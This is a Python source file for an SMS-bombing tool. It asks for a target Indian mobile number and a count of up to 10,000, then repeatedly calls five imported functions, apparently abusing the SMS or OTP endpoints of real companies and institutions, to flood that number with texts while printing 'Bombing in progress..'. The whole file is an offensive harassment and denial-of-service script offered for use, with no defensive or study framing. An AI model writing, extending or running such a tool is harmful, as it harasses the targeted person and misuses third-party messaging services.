from garbage import tatacarapi, tataneuapi, amityapi, shardaapi, anantapi
from tui import ascii_art, check_connection, clear, promotional
import time
from rich.console import Console

console = Console()

class SmsBomber:
    def __init__(self):
        ascii_art()
        print("Checking connection..")
        time.sleep(2)
        check_connection()
        clear()
        promotional()
        clear()
        ascii_art()
        pass

    def api1(self, target): #tatacar
        self.target = target
        global tatacar_response
        tatacar_response = tatacarapi(self.target)
        print(tatacar_response[0] + f", Credit = {tatacar_response[1]}")

    def api2(self, target): #tataneu
        self.target = target
        global tataneu_response
        tataneu_response = tataneuapi(self.target)
        print(tataneu_response[0] + f", Credit = {tataneu_response[1]}")

    def api3(self, target): #amity
        self.target = target
        global amity_response
        amity_response = amityapi(self.target)
        print(amity_response[0] + f", Credit = {amity_response[1]}")

    def api4(self, target): #sharda
        self.target = target
        global sharda_response
        sharda_response = shardaapi(self.target)
        print(sharda_response[0] + f", Credit = {sharda_response[1]}")

    def api5(self, target): #anant
        self.target = target
        global anant_response
        anant_response = anantapi(self.target)
        print(anant_response[0] + f", Credit = {anant_response[1]}")
    

# def main():
bomb = SmsBomber()
target = input("Enter target mobile number (without +91) :")
count = int(input("Enter number of sms to send (max=10,000) :"))
clear()

console.print("[bold red]Bombing in progress..[/bold red]")
sms = 0
while count > sms:
    time.sleep(1)
    #1
    bomb.api1(target)
    if tatacar_response[1] == 0:
            count = count
    else:
        sms = sms + 1

    bomb.api2(target)
    #2
    if tataneu_response[1] == 0:
        count = count
    else:
        sms = sms + 1
    bomb.api3(target)
    #3
    if amity_response[1] == 0:
        count = count
    else:
        sms = sms + 1
    bomb.api4(target)
    #4
    if sharda_response[1] == 0:
        count = count
    else:
        sms = sms + 1
    bomb.api5(target)
    #5
    if anant_response[1] == 0:
        count = count
    else:
        sms = sms + 1


    
    
    



